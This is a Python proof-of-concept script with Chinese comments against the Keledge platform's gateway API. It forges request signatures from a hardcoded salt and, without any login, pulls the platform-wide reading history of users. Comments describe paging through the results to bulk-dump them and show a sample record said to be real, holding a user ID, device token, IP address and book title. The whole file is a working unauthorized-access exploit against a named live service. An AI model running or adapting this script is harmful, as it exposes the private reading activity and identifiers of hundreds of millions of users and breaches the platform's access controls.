#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
可知平台（keledge）Gateway /v1/api/history/list 未授权读取全平台实时用户阅读行为
=============================================================================
- 入口: https://gateway.keledge.com/transfer/v1/api/history/list
- 签名: 复用「签名可伪造」条目
    Token = sha1(按 key 小写排序后 'k=v' 无分隔符直拼 + 盐 'OI2W_YeeUw%OHutldsad1xae1')
    AppId 固定 7，AccessToken/DeviceToken 留空
- 前置: 无需任何账号/登录态
- 判据: HTTP 200 + "Success":true + "Data":{"RecordCount":396021628,"ItemList":[...]}
"""
import hashlib, uuid, time, urllib.parse, urllib.request, ssl, json

SALT = 'OI2W_YeeUw%OHutldsad1xae1'
BASE = 'https://gateway.keledge.com/transfer'
APP_ID = '7'

def forge(params):
    concat = ''.join(f'{k}={params[k]}' for k in sorted(params.keys(), key=lambda k: k.lower()))
    return hashlib.sha1((concat + SALT).encode('utf-8')).hexdigest()

def base_params(api):
    return {
        'AccessToken': '', 'DeviceToken': '',
        'ApiName': api, 'BridgePlatformName': 'kezhi_web',
        'random': '0.00349', 'nonce': str(uuid.uuid4()),
        'AppId': APP_ID,
        'timestamp': time.strftime('%Y-%m-%d %H:%M:%S', time.gmtime()),
        'apiversion': '1.0', 'appversion': '1.9.0',
    }

def call(api, extra=None):
    p = base_params(api)
    if extra:
        p.update(extra)
    p['Token'] = forge(p)
    ctx = ssl.create_default_context(); ctx.check_hostname = False; ctx.verify_mode = ssl.CERT_NONE
    url = BASE + api + '?' + urllib.parse.urlencode(p)
    req = urllib.request.Request(url, headers={'User-Agent': 'Mozilla/5.0'})
    r = urllib.request.urlopen(req, timeout=30, context=ctx)
    return r.status, r.read().decode('utf-8', 'replace')

if __name__ == '__main__':
    # ps=每页条数(实测 50，可调大)，cp=页码；循环 cp 可批量拖取
    s, b = call('/v1/api/history/list', {'ps': '50', 'cp': '1'})
    print(f'[{s}]', b[:2000])
    # ItemList[] 字段: Id/ObjectType/UserId/AqrId/DeviceToken/ActionType/
    #   OrganizationId/GroupId/ObjectId/Ip/CreateTime/AppId/Process/Title/Content{Author,CoverUrl}
    # 命中回显示例（真实数据）:
    # {"Success":true,"Code":200,"Data":{"RecordCount":396021628,"ItemList":[
    #   {"Id":7246439347208060934,"ObjectType":104,"UserId":445821283,"AqrId":"P00141-01",
    #    "DeviceToken":"c317ed72-f1e9-e630-a47a-f21e8bc1c391","ActionType":3,
    #    "OrganizationId":986361,"GroupId":1075424638911123456,"ObjectId":1075424639020175360,
    #    "Ip":"218.200.73.69","CreateTime":"2026-11-11T16:55:16","AppId":7,"Process":0.0032,
    #    "Title":"商标法：原理与判例","Content":{"Author":"孔祥俊 著","CoverUrl":"..."}}]}}